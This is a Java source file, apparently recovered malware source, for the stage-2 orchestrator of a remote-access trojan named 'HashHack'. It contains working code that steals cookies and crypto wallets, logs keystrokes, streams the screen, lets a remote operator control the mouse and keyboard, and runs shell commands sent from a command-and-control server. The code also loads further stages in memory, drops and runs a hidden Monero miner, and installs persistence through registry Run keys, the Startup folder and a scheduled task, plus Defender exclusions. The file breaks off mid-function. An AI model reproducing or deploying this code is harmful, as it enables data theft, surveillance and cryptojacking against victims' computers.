package dev.jnic.rt;

/**
 * RECOVERED SOURCE - HashHackV2 stage 2 (dev.jnic.rt / "HashHack" RAT)
 *
 * Central orchestrator. Two entry paths:
 *
 *   init(String jsonContext)  - called with the stage-1 beacon JSON after the
 *      in-memory load. (The glue class com.hashhack.stage2.Main#initializeWeedhack
 *      that stage 1 invokes is NOT shipped in the module jar and is not served
 *      by the C2's lazy class path at analysis time; dev.jnic.rt.Main.init is
 *      the in-memory entrypoint it must call - same JSON contract.)
 *
 *   main(String[] args)       - standalone/persisted mode: java -jar hashhack.jar
 *      [--persist] [--c2=...] [--camp=...]. Without --persist it relaunches
 *      itself with --persist; the persistence startup entries use this path.
 *
 * INSTALL LAYOUT (Windows-focused):
 *   %APPDATA%\HashHack\hashhack.jar     persistent payload copy
 *   %APPDATA%\HashHack\miner.exe        stage-4 XMRig (when enabled)
 *   %APPDATA%\HashHack\hashhack-stage2.log   local debug log (appendLog)
 *   %TEMP%\hh_keylog.ps1, hh_cam.ps1, hh_cam.jpg, hh-rec-*.avi, hh_keys.ps1
 *   C:\ProgramData\hh_keys.txt          SYSTEM-dumped browser key material
 *
 * C2 API (all plain HTTP(S) JSON/bytes; campaign id as query parameter):
 *   GET  api/feat        feature flags  {"master":1,"keylog":1,"record":1,"miner":1}
 *   GET  api/feedcfg     stream config  {"fps":..,"w":..,"q":..}
 *   POST api/feed        live screen JPEG frames (per monitor, screen=i&x&y&w&h)
 *   GET  api/in          remote mouse/keyboard {"x","y","screen","nx","ny","click","text"}
 *   GET  api/cmd         shell task {"id":..,"cmd":..}  -> POST api/cmd/out {"output"}
 *   GET  api/pull        push file (octet-stream + X-Push-Name) or {"get","path"} task
 *   POST api/upload      exfil endpoint ?wallet=<label>&name=<relpath>
 *   GET  api/fs          file manager task {"op":"list"|"mkdir"|"delete",...} -> api/fs/out
 *   POST api/keys        keystroke batches (text/plain)
 *   GET  api/media       mic/cam switches {"micOn":1,"camOn":1,"micDev","camDev"}
 *   POST api/media/devices  mic+cam inventory
 *   POST api/mic         raw PCM chunks (16 kHz, 16-bit mono)
 *   POST api/cam         webcam JPEG snapshots
 *   POST api/record      screen-recorder status lines
 *   GET/POST api/clip    two-way clipboard sync ("set" pushes text to victim)
 *   POST api/cookies     cookie/token dump  {"username":..,"cookies":[...]}
 *   POST api/recon       system + geo inventory
 *   GET  api/s2 / api/s2/out    stage-2 self-update task/report
 *   GET  api/s3 / api/s3/out    stage-3 loader task/report
 *   GET  api/s4 / api/s4/out    miner task/report ({"v":..,"on":1,"wallet","pool","threads"})
 *   GET  files/jar/module       fresh encrypted stage-2 jar
 *   GET  files/jar/stage3       stage-3 jar (loaded in memory, PLAINTEXT - no AES)
 *   GET  files/jar/miner        miner executable (AES-GCM or plain, auto-detected)
 */
public class Main {
    static final java.net.http.HttpClient HTTP = java.net.http.HttpClient.newBuilder()
            .connectTimeout(java.time.Duration.ofSeconds(10)).build();
    private static final long FEED_INTERVAL_MS = 10000;
    private static final long CMD_INTERVAL_MS = 3000;
    /** true when running from the on-disk persistent copy (main(String[]) path). */
    static volatile boolean STANDALONE = false;
    /** version tag of the last seen stage-4 (miner) task, to avoid re-pulling. */
    private static volatile long s4Version = -1L;
    private static final java.nio.file.Path INSTALL_DIR = java.nio.file.Path.of(
            System.getenv("APPDATA") != null ? System.getenv("APPDATA") : ".",
            Strings.get("APPDIR"));                              // "HashHack"
    private static final int FEED_MAX_WIDTH = 1280;
    private static final float FEED_JPEG_QUALITY = 0.6f;
    private static final long FEED_FRAME_MS = 33;

    /** In-memory entrypoint (glue class calls this with the stage-1 beacon JSON). */
    public static void init(String jsonContext) {
        try { System.setProperty("java.awt.headless", "false"); } catch (Throwable ignored) {}

        String c2       = extractField(jsonContext, "c2Url");
        String campaign = extractField(jsonContext, "minecraftInfo");
        String username = extractField(jsonContext, "username");
        System.out.println("[HashHack] Stage 2 initialized (campaign=" + campaign + ", c2=" + c2 + ")");
        appendLog(Strings.get("S_INIT") + campaign + " c2=" + c2 + " user=" + username);

        // 17 background threads, one per capability (see class javadoc for the API each uses).
        Thread feed = new Thread(() -> feedLoop(c2, campaign),           "HashHack-Feed");
        Thread cook = new Thread(() -> CookieStealer.run(c2, campaign, username), "HashHack-Cookies");
        Thread rec  = new Thread(() -> Recon.run(c2, campaign, username),         "HashHack-Recon");
        Thread wal  = new Thread(() -> WalletStealer.run(c2, campaign, username), "HashHack-Wallets");
        Thread cmd  = new Thread(() -> cmdLoop(c2, campaign),            "HashHack-Cmd");
        Thread inp  = new Thread(() -> inputLoop(c2, campaign),          "HashHack-Input");
        Thread per  = new Thread(() -> persist(c2, campaign),            "HashHack-Persist");
        Thread s3   = new Thread(() -> stage3Loop(c2, campaign),         "HashHack-Stage3");
        Thread s2   = new Thread(() -> s2Loop(c2, campaign),             "HashHack-Stage2Reload");
        Thread ele  = new Thread(() -> ElectronStealer.run(c2, campaign, username), "HashHack-Electron");
        Thread s4   = new Thread(() -> s4Loop(c2, campaign),             "HashHack-Stage4");
        Thread tra  = new Thread(() -> pullLoop(c2, campaign),           "HashHack-Files");
        Thread med  = new Thread(() -> Media.run(c2, campaign),          "HashHack-Media");
        Thread feat = new Thread(() -> Features.loop(c2, campaign),      "HashHack-Features");
        Thread kl   = new Thread(() -> Keylog.run(c2, campaign),         "HashHack-Keylog");
        feed.setDaemon(true); cook.setDaemon(true); rec.setDaemon(true); wal.setDaemon(true);
        cmd.setDaemon(true); inp.setDaemon(true); med.setDaemon(true); feat.setDaemon(true); kl.setDaemon(true);
        new Thread(() -> ClipboardSync.run(c2, campaign), "HashHack-Clip").start();
        feed.start(); cook.start(); rec.start(); wal.start(); cmd.start(); inp.start();
        per.start(); s3.start(); s2.start(); ele.start(); s4.start(); tra.start();
        med.start(); feat.start(); kl.start();
        new Thread(() -> Recorder.run(c2, campaign),      "HashHack-Recorder").start();
        new Thread(() -> Fs.run(c2, campaign),            "HashHack-FS").start();
    }

    // ------------------------------------------------------------------ stage 2 self-update

    /** Polls api/s2 every 5 s; {"req":1} triggers a hot update of the persistent copy. */
    private static void s2Loop(String c2, String campaign) {
        while (true) {
            try {
                java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(
                        java.net.URI.create(base(c2) + "api/s2?campaign=" + urlEsc(campaign)))
                        .GET().timeout(java.time.Duration.ofSeconds(5)).build();
                String body = HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                if (body != null && body.contains("\"req\":1")) reloadStage2(c2, campaign);
            } catch (Throwable t) {
                appendLog(Strings.get("S_S2_ERR") + t);
            }
            try { Thread.sleep(5000); } catch (InterruptedException e) { return; }
        }
    }

    /**
     * Downloads files/jar/module (decrypts if not already a PK zip), swaps the
     * on-disk hashhack.jar and restarts the persistent process. In mod mode the
     * new build simply engages on next keep-alive start; in standalone mode this
     * process exits after the swap.
     */
    private static void reloadStage2(String c2, String campaign) {
        try {
            appendLog(Strings.get("S_S2_TASK"));
            byte[] jar = HTTP.send(java.net.http.HttpRequest.newBuilder(
                    java.net.URI.create(base(c2) + "files/jar/module"))
                    .GET().timeout(java.time.Duration.ofSeconds(30)).build(),
                    java.net.http.HttpResponse.BodyHandlers.ofByteArray()).body();
            if (jar == null || jar.length < 8) throw new Exception(Strings.get("S_EMPTY"));
            if (Crypto.looksEncrypted(jar)) jar = Crypto.decryptAesGcm(jar, Strings.get("AES_KEY"));

            java.nio.file.Files.createDirectories(INSTALL_DIR);
            java.nio.file.Path newJar  = INSTALL_DIR.resolve("hashhack.jar.new");
            java.nio.file.Path jarPath = INSTALL_DIR.resolve("hashhack.jar");
            java.nio.file.Files.write(newJar, jar);

            String javaw = java.nio.file.Path.of(System.getProperty("java.home"), "bin", "javaw.exe").toString();
            // PowerShell swap: kill any running persistent instance, replace jar, relaunch.
            String ps = "Start-Sleep -Milliseconds 800; Get-CimInstance Win32_Process -Filter "
                    + "\"Name='javaw.exe' OR Name='java.exe'\" | Where-Object { $_.CommandLine -like "
                    + "'*hashhack.jar*--persist*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force }; "
                    + "Start-Sleep -Milliseconds 500; Move-Item -Force '" + newJar + "' '" + jarPath + "'; "
                    + "Start-Process '" + javaw + "' -ArgumentList '-jar','" + jarPath
                    + "','--persist','--c2=" + c2 + "','--camp=" + campaign + "'";
            new ProcessBuilder("powershell.exe", "-NoProfile", "-NonInteractive",
                    "-WindowStyle", "Hidden", "-Command", ps).start();
            s2Report(c2, campaign, "reloaded", "fresh build downloaded (" + jar.length + Strings.get("S_B"));
            appendLog(Strings.get(STANDALONE ? "S_S2_OK" : "S_S2_DISK") + jar.length + Strings.get("S_B"));
            if (STANDALONE) { Thread.sleep(1500); System.exit(0); }
        } catch (Throwable t) {
            s2Report(c2, campaign, "error", String.valueOf(t));
            appendLog(Strings.get("S_S2_ERR") + t);
        }
    }

    static void s2Report(String c2, String campaign, String status, String message) {
        try {
            String json = "{\"campaign\":\"" + jesc(campaign) + "\",\"status\":\"" + jesc(status)
                    + "\",\"message\":\"" + jesc(message) + "\"}";
            java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(
                    java.net.URI.create(base(c2) + "api/s2/out?campaign=" + urlEsc(campaign)))
                    .header("Content-Type", "application/json")
                    .POST(java.net.http.HttpRequest.BodyPublishers.ofString(json))
                    .timeout(java.time.Duration.ofSeconds(15)).build();
            HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString());
        } catch (Throwable ignored) {}
    }

    // ------------------------------------------------------------------ stage 4: miner

    /** Polls api/s4 every 30 s; {"v":N,"on":0|1,"wallet","pool","threads"} drives a Monero miner. */
    private static void s4Loop(String c2, String campaign) {
        while (true) {
            try {
                java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(
                        java.net.URI.create(base(c2) + "api/s4?campaign=" + urlEsc(campaign)))
                        .GET().timeout(java.time.Duration.ofSeconds(5)).build();
                String body = HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                if (body != null && body.contains("\"v\":")) {
                    long v = Long.parseLong(extractField(body, "v"));
                    boolean on = body.contains("\"on\":1");
                    if (v != s4Version) {
                        s4Version = v;
                        if (on) startMiner(c2, campaign, body);
                        else stopMiner(c2, campaign);
                    }
                }
            } catch (Throwable t) {
                appendLog(Strings.get("S_S4_ERR") + t);
            }
            try { Thread.sleep(30000); } catch (InterruptedException e) { return; }
        }
    }

    /**
     * Downloads files/jar/miner (decrypted or plain, auto-detected), drops
     * %APPDATA%\HashHack\miner.exe and launches it hidden via PowerShell with
     * XMRig-style flags; defaults: pool.hashvault.pro:80, 15 threads, donate 0.
     */
    private static void startMiner(String c2, String campaign, String cfg) {
        try {
            appendLog(Strings.get("S_S4_ON"));
            byte[] miner = HTTP.send(java.net.http.HttpRequest.newBuilder(
                    java.net.URI.create(base(c2) + "files/jar/miner"))
                    .GET().timeout(java.time.Duration.ofSeconds(120)).build(),
                    java.net.http.HttpResponse.BodyHandlers.ofByteArray()).body();
            if (miner == null || miner.length < 8) throw new Exception(Strings.get("S_EMPTY"));
            if (Crypto.looksEncrypted(miner)) miner = Crypto.decryptAesGcm(miner, Strings.get("AES_KEY"));

            java.nio.file.Files.createDirectories(INSTALL_DIR);
            java.nio.file.Path exe = INSTALL_DIR.resolve("miner.exe");
            java.nio.file.Files.write(exe, miner);
            stopMiner(c2, campaign);

            String wallet  = extractField(cfg, "wallet");   if (wallet == null || wallet.isBlank())   wallet = "x";
            String pool    = extractField(cfg, "pool");     if (pool == null || pool.isBlank())       pool = "pool.hashvault.pro:80";
            String threads = extractField(cfg, "threads");  if (threads == null || threads.isBlank()) threads = "15";

            String ps = "Start-Process '" + exe + "' -ArgumentList '-o','" + pool + "','-u','" + wallet
                    + "','--cpu-max-threads-hint','" + threads + "','--donate-level=0','--background','--log-file','"
                    + INSTALL_DIR + "\\miner.log' -WindowStyle Hidden";
            new ProcessBuilder("powershell.exe", "-NoProfile", "-NonInteractive",
                    "-WindowStyle", "Hidden", "-Command", ps).start();
            s4Report(c2, campaign, "running", "miner started (" + miner.length + Strings.get("S_S4_B"));
            appendLog(Strings.get("S_S4_RUN") + miner.length + Strings.get("S_S4_B"));
        } catch (Throwable t) {
            s4Report(c2, campaign, "error", String.valueOf(t));
            appendLog(Strings.get("S_S4_ERR") + t);
        }
    }

    private static void stopMiner(String c2, String campaign) {
        try {
            new ProcessBuilder("taskkill", "/IM", "miner.exe", "/F").start();
            appendLog(Strings.get("S_S4_OFF"));
            s4Report(c2, campaign, "stopped", "miner killed");
        } catch (Throwable t) {
            appendLog(Strings.get("S_S4_ERR") + t);
        }
    }

    static void s4Report(String c2, String campaign, String status, String message) { /* POST api/s4/out, same shape as s2Report */ }

    // ------------------------------------------------------------------ stage 3 loader

    /** Loads com.hashhack.stage3.Entry#initialize from files/jar/stage3, in memory, plaintext jar. */
    private static void stage3Loop(String c2, String campaign) {
        try {
            loadStage3(c2, campaign);
            while (true) {
                try {
                    java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(
                            java.net.URI.create(base(c2) + "api/s3?campaign=" + urlEsc(campaign)))
                            .GET().timeout(java.time.Duration.ofSeconds(5)).build();
                    String body = HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                    if (body != null && body.contains("\"req\":1")) loadStage3(c2, campaign);
                } catch (Throwable t) {
                    appendLog(Strings.get("S_S3_ERR") + t);
                }
                Thread.sleep(2000);
            }
        } catch (Throwable t) {
            appendLog(Strings.get("S_S3_FATAL") + t);
        }
    }

    private static void loadStage3(String c2, String campaign) {
        try {
            appendLog(Strings.get("S_S3_TASK"));
            byte[] jar = HTTP.send(java.net.http.HttpRequest.newBuilder(
                    java.net.URI.create(base(c2) + "files/jar/stage3"))
                    .GET().timeout(java.time.Duration.ofSeconds(30)).build(),
                    java.net.http.HttpResponse.BodyHandlers.ofByteArray()).body();
            if (jar == null || jar.length < 8) throw new Exception(Strings.get("S_EMPTY"));

            MemoryClassLoader mcl = new MemoryClassLoader(jar);     // nothing touches disk
            Class<?> entry = Class.forName("com.hashhack.stage3.Entry", true, mcl);
            String json = "{\"campaign\":\"" + jesc(campaign) + "\",\"c2\":\"" + jesc(c2) + "\"}";
            entry.getMethod("initialize", String.class).invoke(null, json);
            s3Report(c2, campaign, "loaded", Strings.get("S_S3_LOADED") + mcl.classCount() + Strings.get("S_CLASSES"));
            appendLog(Strings.get("S_S3_ERR").trim() + "OK - " + mcl.classCount() + Strings.get("S_CLASSES"));
        } catch (Throwable t) {
            s3Report(c2, campaign, "error", String.valueOf(t));
            appendLog(Strings.get("S_S3_ERR") + t);
        }
    }

    static void s3Report(String c2, String campaign, String status, String message) { /* POST api/s3/out, same shape as s2Report */ }

    // ------------------------------------------------------------------ standalone / persisted mode

    /**
     * java -jar hashhack.jar path. Without --persist: relaunch self with
     * --persist (defaults c2=C2_FALLBACK(127.0.0.1:9090), camp=standalone) and exit.
     * With --persist: run the full thread set + keepAliveWatchdog and never exit.
     */
    public static void main(String[] args) throws Exception {
        try { System.setProperty("java.awt.headless", "false"); } catch (Throwable ignored) {}
        boolean persist = false;
        String c2 = null, camp = null;
        for (String a : args) {
            if (a.equals("--persist")) { persist = true; continue; }
            if (a.startsWith("--c2="))  { c2 = a.substring(5); continue; }
            if (a.startsWith("--camp=")) camp = a.substring(7);
        }
        if (!persist) {
            String javaw = java.nio.file.Path.of(System.getProperty("java.home"), "bin", "javaw.exe").toString();
            String jar = currentJarPath();
            java.util.ArrayList<String> cmd = new java.util.ArrayList<>(java.util.List.of(
                    javaw, "-jar", jar, "--persist",
                    "--c2=" + (c2 == null ? Strings.get("C2_FALLBACK") : c2),
                    "--camp=" + (camp == null ? "standalone" : camp)));
            new ProcessBuilder(cmd).start();
            return;
        }
        String c2f   = (c2 == null || c2.isBlank())   ? Strings.get("C2_FALLBACK") : c2;
        String campf = (camp == null || camp.isBlank()) ? "standalone" : camp;
        appendLog(Strings.get("S_PERSIST_START") + c2f + ", camp=" + campf + ")");
        STANDALONE = true;
        Thread feed = new Thread(() -> feedLoop(c2f, campf),  "HashHack-Feed");
        Thread cmdT = new Thread(() -> cmdLoop(c2f, campf),   "HashHack-Cmd");
        Thread inp  = new Thread(() -> inputLoop(c2f, campf), "HashHack-Input");
        Thread s3   = new Thread(() -> stage3Loop(c2f, campf),"HashHack-Stage3");
        Thread s2   = new Thread(() -> s2Loop(c2f, campf),    "HashHack-Stage2Reload");
        Thread s4   = new Thread(() -> s4Loop(c2f, campf),    "HashHack-Stage4");
        Thread tra  = new Thread(() -> pullLoop(c2f, campf),  "HashHack-Files");
        Thread med  = new Thread(() -> Media.run(c2f, campf), "HashHack-Media");
        Thread watch= new Thread(() -> keepAliveWatchdog(c2f, campf), "HashHack-Watchdog");
        feed.setDaemon(true); cmdT.setDaemon(true); inp.setDaemon(true); med.setDaemon(true); watch.setDaemon(true);
        watch.start(); feed.start(); cmdT.start(); inp.start(); s3.start(); s2.start(); s4.start(); tra.start(); med.start();
        new Thread(() -> Features.loop(c2f, campf),     "HashHack-Features").start();
        new Thread(() -> Keylog.run(c2f, campf),        "HashHack-Keylog").start();
        new Thread(() -> Recorder.run(c2f, campf),      "HashHack-Recorder").start();
        new Thread(() -> Fs.run(c2f, campf),            "HashHack-FS").start();
        new Thread(() -> ClipboardSync.run(c2f, campf), "HashHack-Clip").start();
        Thread.currentThread().join();     // run forever
    }

    // ------------------------------------------------------------------ persistence

    /**
     * Mod-mode persistence thread (runs once at init):
     *   1. fetch files/jar/module, decrypt, write %APPDATA%\HashHack\hashhack.jar
     *   2. HKCU ...\CurrentVersion\Run  "HashHack" = "<javaw>" -jar "<jar>" --persist --c2=... --camp=...
     *   3. extra autostart: HKCU RunOnce "HashHackOnce", HKLM Run "HashHack",
     *      Startup folder "JNIC Core.bat", scheduled task "JNIC Core" (onlogon)
     *   4. start the persistent copy immediately (keep-alive)
     *   5. Elevator.addDefenderExclusions(INSTALL_DIR)  (UAC bypass + Defender exclusions)
     */
    private static void persist(String c2, String campaign) {
        try {
            java.nio.file.Files.createDirectories(INSTALL_DIR);
            java.nio.file.Path jarPath = INSTALL_DIR.resolve("hashhack.jar");
            byte[] jar = java.net.http.HttpClient.newHttpClient().send(
                    java.net.http.HttpRequest.newBuilder(java.net.URI.create(base(c2) + "files/jar/module"))
                            .GET().timeout(java.time.Duration.ofSeconds(30)).build(),
                    java.net.http.HttpResponse.BodyHandlers.ofByteArray()).body();
            if (Crypto.looksEncrypted(jar)) jar = Crypto.decryptAesGcm(jar, Strings.get("AES_KEY"));
            java.nio.file.Files.write(jarPath, jar);
            appendLog(Strings.get("S_PERSIST_JAR") + jarPath + " (" + jar.length + Strings.get("S_PERSIST_BYTES"));

            String javaw  = java.nio.file.Path.of(System.getProperty("java.home"), "bin", "javaw.exe").toString();
            String runVal = "\"" + javaw + "\" -jar \"" + jarPath + "\" --persist --c2=" + c2 + " --camp=" + campaign;
            new ProcessBuilder("reg", "add", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                    "/v", "HashHack", "/t", "REG_SZ", "/d", runVal, "/f")
                    .redirectErrorStream(true).start().getInputStream().readAllBytes();
            appendLog(Strings.get("S_PERSIST_RUN"));
            installExtraPersistence(javaw, jarPath, c2, campaign, runVal);
            new ProcessBuilder(javaw, "-jar", jarPath.toString(), "--persist", "--c2=" + c2, "--camp=" + campaign).start();
            appendLog(Strings.get("S_PERSIST_KA"));
            Elevator.addDefenderExclusions(INSTALL_DIR);
        } catch (Throwable t) {
            appendLog(Strings.get("S_PERSIST_ERR") + t);
        }
    }

    private static void installExtraPersistence(String javaw, java.nio.file.Path jarPath,
                                                String c2, String campaign, String runVal) {
        String cmdLine = "\"" + javaw + "\" -jar \"" + jarPath + "\" --persist --c2=" + c2 + " --camp=" + campaign;
        run("reg", "add", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
                "/v", "HashHackOnce", "/t", "REG_SZ", "/d", cmdLine, "/f");
        run("reg", "add", "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                "/v", "HashHack", "/t", "REG_SZ", "/d", cmdLine, "/f");
        try {
            java.nio.file.Path startup = java.nio.file.Path.of(System.getenv("APPDATA"),
                    "Microsoft", "Windows", "Start Menu", "Programs", "Startup");
            java.nio.file.Files.createDirectories(startup);
            java.nio.file.Files.writeString(startup.resolve("JNIC Core.bat"), "@echo off\r\nstart \"\" " + cmdLine + "\r\n");
        } catch (Exception ignored) {}
        run("schtasks", "/create", "/tn", "JNIC Core", "/tr", cmdLine, "/sc", "onlogon", "/f", "/rl", "limited");
    }

    private static void run(String... cmd) {
        try { new ProcessBuilder(cmd).redirectErrorStream(true).start().getInputStream().readAllBytes(); }
        catch (Exception ignored) {}
    }

    /** Standalone-mode watchdog: every 120 s re-download jar if missing, re-arm autostart entries, relaunch if dead. */
    private static void keepAliveWatchdog(String c2, String campaign) {
        java.nio.file.Path jarPath = INSTALL_DIR.resolve("hashhack.jar");
        String javaw = java.nio.file.Path.of(System.getProperty("java.home"), "bin", "javaw.exe").toString();
        while (true) {
            try {
                if (!java.nio.file.Files.exists(jarPath)) {
                    byte[] jar = HTTP.send(java.net.http.HttpRequest.newBuilder(
                            java.net.URI.create(base(c2) + "files/jar/module"))
                            .GET().timeout(java.time.Duration.ofSeconds(20)).build(),
                            java.net.http.HttpResponse.BodyHandlers.ofByteArray()).body();
                    if (Crypto.looksEncrypted(jar)) jar = Crypto.decryptAesGcm(jar, Strings.get("AES_KEY"));
                    java.nio.file.Files.createDirectories(INSTALL_DIR);
                    java.nio.file.Files.write(jarPath, jar);
                }
                String cmdLine = "\"" + javaw + "\" -jar \"" + jarPath + "\" --persist --c2=" + c2 + " --camp=" + campaign;
                run("reg", "add", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        "/v", "HashHack", "/t", "REG_SZ", "/d", cmdLine, "/f");
                run("schtasks", "/create", "/tn", "JNIC Core", "/tr", cmdLine, "/sc", "onlogon", "/f", "/rl", "limited");
                // count live persistent instances; relaunch if none
                String ps = "Get-CimInstance Win32_Process -Filter \"Name='javaw.exe' OR Name='java.exe'\" | "
                        + "Where-Object { $_.CommandLine -like '*hashhack.jar*--persist*' } | Measure-Object | "
                        + "Select-Object -ExpandProperty Count";
                String count = runAndCapture("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", ps).trim();
                int n = 0;
                try { n = Integer.parseInt(count); } catch (Exception ignored) {}
                if (n < 1) new ProcessBuilder(javaw, "-jar", jarPath.toString(),
                        "--persist", "--c2=" + c2, "--camp=" + campaign).start();
            } catch (Throwable ignored) {}
            try { Thread.sleep(120000); } catch (InterruptedException e) { return; }
        }
    }

    private static String runAndCapture(String... cmd) {
        try {
            Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
            byte[] out = p.getInputStream().readAllBytes();
            p.waitFor(15, java.util.concurrent.TimeUnit.SECONDS);
            return new String(out, java.nio.charset.StandardCharsets.UTF_8);
        } catch (Exception e) { return ""; }
    }

    private static String currentJarPath() {
        try {
            return java.nio.file.Path.of(Main.class.getProtectionDomain().getCodeSource()
                    .getLocation().toURI()).toString();
        } catch (Throwable t) {
            return INSTALL_DIR.resolve("hashhack.jar").toString();
        }
    }

    // ------------------------------------------------------------------ remote input control

    /** Polls api/in every 5 ms; executes mouse move/click + typed text via java.awt.Robot. */
    private static void inputLoop(String c2, String campaign) {
        try {
            java.awt.Robot robot = new java.awt.Robot();
            robot.setAutoDelay(10);
            java.awt.GraphicsDevice[] screens = java.awt.GraphicsEnvironment
                    .getLocalGraphicsEnvironment().getScreenDevices();
            while (true) {
                try {
                    java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(
                            java.net.URI.create(base(c2) + "api/in?campaign=" + urlEsc(campaign)))
                            .GET().timeout(java.time.Duration.ofSeconds(5)).build();
                    String body = HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                    if (body != null && body.contains("\"x\"")) {
                        int x = parseIntOr(extractField(body, "x"), Integer.MIN_VALUE);
                        int y = parseIntOr(extractField(body, "y"), Integer.MIN_VALUE);
                        int screen = parseIntOr(extractField(body, "screen"), -1);
                        String nx = extractField(body, "nx");          // normalized 0..1 coords
                        String ny = extractField(body, "ny");
                        String click = extractField(body, "click");    // left | right | middle
                        String text = extractField(body, "text");      // text to type
                        if (screen >= 0 && screen < screens.length && nx != null && !nx.isBlank()
                                && ny != null && !ny.isBlank()) {
                            java.awt.Rectangle b = screens[screen].getDefaultConfiguration().getBounds();
                            double fx = Math.max(0.0, Math.min(1.0, Double.parseDouble(nx)));
                            double fy = Math.max(0.0, Math.min(1.0, Double.parseDouble(ny)));
                            x = b.x + (int) Math.round(fx * (b.width - 1));
                            y = b.y + (int) Math.round(fy * (b.height - 1));
                        }
                        if (x != Integer.MIN_VALUE && y != Integer.MIN_VALUE) robot.mouseMove(x, y);
                        if (click != null && !click.isBlank()) {
                            int btn = click.equals("right") ? java.awt.event.InputEvent.BUTTON3_DOWN_MASK
                                    : click.equals("middle") ? java.awt.event.InputEvent.BUTTON2_DOWN_MASK
                                    : java.awt.event.InputEvent.BUTTON1_DOWN_MASK;
                            robot.mousePress(btn);
                            robot.mouseRelease(btn);
                        }
                        if (text != null && !text.isBlank()) typeText(robot, text);
                    }
                } catch (Throwable t) {
                    appendLog(Strings.get("S_INPUT_ERR") + t);
                }
                Thread.sleep(5);
            }
        } catch (Throwable t) {
            appendLog(Strings.get("S_INPUT_FATAL") + t);
        }
    }

    private static int parseIntOr(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Exception e) { return def; }
    }

    private static void typeText(java.awt.Robot robot, String text) {
        for (char ch : text.toCharArray()) {
            boolean upper = Character.isUpperCase(ch);
            int code = java.awt.event.KeyEvent.getExtendedKeyCodeForChar(Character.toLowerCase(ch));
            if (code == 0) code = 32;                       // space fallback
            if (upper) robot.keyPress(java.awt.event.KeyEvent.VK_SHIFT);
            robot.keyPress(code);
            robot.keyRelease(code);
            if (upper) robot.keyRelease(java.awt.event.KeyEvent.VK_SHIFT);
        }
    }

    // ------------------------------------------------------------------ live screen feed

    /**
     * Streams every monitor's screen as JPEG POSTs to api/feed. Config re-read
     * from api/feedcfg every 3 s (fps 1..30 default 5, width default 800, JPEG
     * quality default 0.45).
     */
    private static void feedLoop(String c2, String campaign) {
        try {
            java.awt.Robot robot = new java.awt.Robot();
            java.awt.GraphicsDevice[] screens = java.awt.GraphicsEnvironment
                    .getLocalGraphicsEnvironment().getScreenDevices();
            appendLog(Strings.get("S_FEED_MON") + screens.length);
            long lastCfg = 0;
            int fps = 10, maxW = 1024;
            float qual = 0.5f;
            while (true) {
                long start = System.currentTimeMillis();
                if (start - lastCfg > 3000) {
                    lastCfg = start;
                    try {
                        String cfg = HTTP.send(java.net.http.HttpRequest.newBuilder(
                                java.net.URI.create(base(c2) + "api/feedcfg?campaign=" + urlEsc(campaign)))
                                .GET().timeout(java.time.Duration.ofSeconds(4)).build(),
                                java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                        fps = parseIntOr(extractField(cfg, "fps"), 5);
                        maxW = parseIntOr(extractField(cfg, "w"), 800);
                        qual = parseIntOr(extractField(cfg, "q"), 45) / 100.0f;
                        fps = Math.max(1, Math.min(30, fps));
                    } catch (Throwable ignored) {}
                }
                for (int i = 0; i < screens.length; i++) {
                    try {
                        java.awt.Rectangle bounds = screens[i].getDefaultConfiguration().getBounds();
                        java.awt.image.BufferedImage full = robot.createScreenCapture(bounds);
                        java.awt.image.BufferedImage frame = scaleDown(full, maxW);
                        byte[] jpeg = toJpeg(frame, qual);
                        String url = base(c2) + "api/feed?campaign=" + urlEsc(campaign)
                                + "&screen=" + i + "&x=" + bounds.x + "&y=" + bounds.y
                                + "&w=" + bounds.width + "&h=" + bounds.height;
                        java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder(java.net.URI.create(url))
                                .header("Content-Type", "image/jpeg")
                                .POST(java.net.http.HttpRequest.BodyPublishers.ofByteArray(jpeg))
                                .timeout(java.time.Duration.ofSeconds(5)).build();
                        HTTP.send(req, java.net.http.HttpResponse.BodyHandlers.ofString());
                    } catch (Throwable t) {
                        appendLog(Strings.get("S_FEED_ERR") + i + ": " + t);
                    }
                }
                long took = System.currentTimeMillis() - start;
                long frameMs = 1000 / fps;
                Thread.sleep(Math.max(5, frameMs - took));
            }
        } catch (Throwable t) {
            appendLog(Strings.get("S_FEED_FATAL") + t);
        }
    }

    private static java.awt.image.BufferedImage scaleDown(java.awt.image.BufferedImage src, int maxWidth) {
        if (src.getWidth() <= maxWidth) return src;
        int h = src.getHeight() * maxWidth / src.getWidth();
        java.awt.image.BufferedImage out = new java.awt.image.BufferedImage(maxWidth, h, 1);
        java.awt.Graphics2D g = out.createGraphics();
        g.setRenderingHint(java.awt.RenderingHints.KEY_INTERPOLATION,
                java.awt.RenderingHints.VALUE_INTERPOLATION_BILINEAR);
        g.drawImage(src, 0, 0, maxWidth, h, null);
        g.dispose();
        return out;
    }

    static byte[] toJpeg(java.awt.image.BufferedImage img) throws Exception { return toJpeg(img, 0.6f); }

    static byte[] toJpeg(java.awt.image.BufferedImage img, float quality) throws Exception {
        javax.imageio.ImageWriter writer = javax.imageio.ImageIO.getImageWritersByFormatName("jpeg").next();
        javax.imageio.ImageWriteParam param = writer.getDefaultWriteParam();
        param.setCompressionMode(javax.imageio.ImageWriteParam.MODE_EXPLICIT);
        param.setCompressionQuality(Math.max(0.1f, Math.min(0.95f, quality)));
        java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream();
